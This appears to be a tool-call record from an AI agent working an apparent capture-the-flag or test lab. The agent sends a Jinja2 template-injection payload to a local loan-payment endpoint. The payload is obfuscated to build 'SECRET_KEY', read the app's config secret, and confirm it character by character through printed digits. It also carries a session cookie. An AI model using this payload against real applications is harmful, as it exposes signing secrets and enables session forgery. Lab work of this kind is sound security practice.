# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s; if '1' → v=='yoursecret'; other digits reveal surrounding substrings to confirm exact value","directly_call_identifier":"secret_key_test_yoursecret_pattern","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"headers":"Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI","https":"auto","method":"GET","query-params":"principal={%set k='SECRET' ~ ('%c' % 95) ~ 'KEY'%}{%set v = ('%(' ~ k ~ ')s') % config%}{%if v == 'yoursecret'%}{%print(1)%}{%endif%}{%if 'rs' in v%}{%print(2)%}{%endif%}{%if 'ty' in v%}{%print(3)%}{%endif%}{%if '_' in v%}{%print(4)%}{%endif%}{%if 'yo' in v%}{%print(5)%}{%endif%}{%if 'et' in v%}{%print(6)%}{%endif%}{%if 'our' in v%}{%print(7)%}{%endif%}{%if 'se' in v%}{%print(8)%}{%endif%}{%if 're' in v%}{%print(9)%}{%endif%}{%if 'cr' in v%}{%print(0)%}{%endif%}{%print(7*7)%}\u0026payment=212.47\u0026term=60","redirect-times":0,"show-request":"no","timeout":10,"url":"http://127.0.0.1:32848/total_loan_payments"}}
```

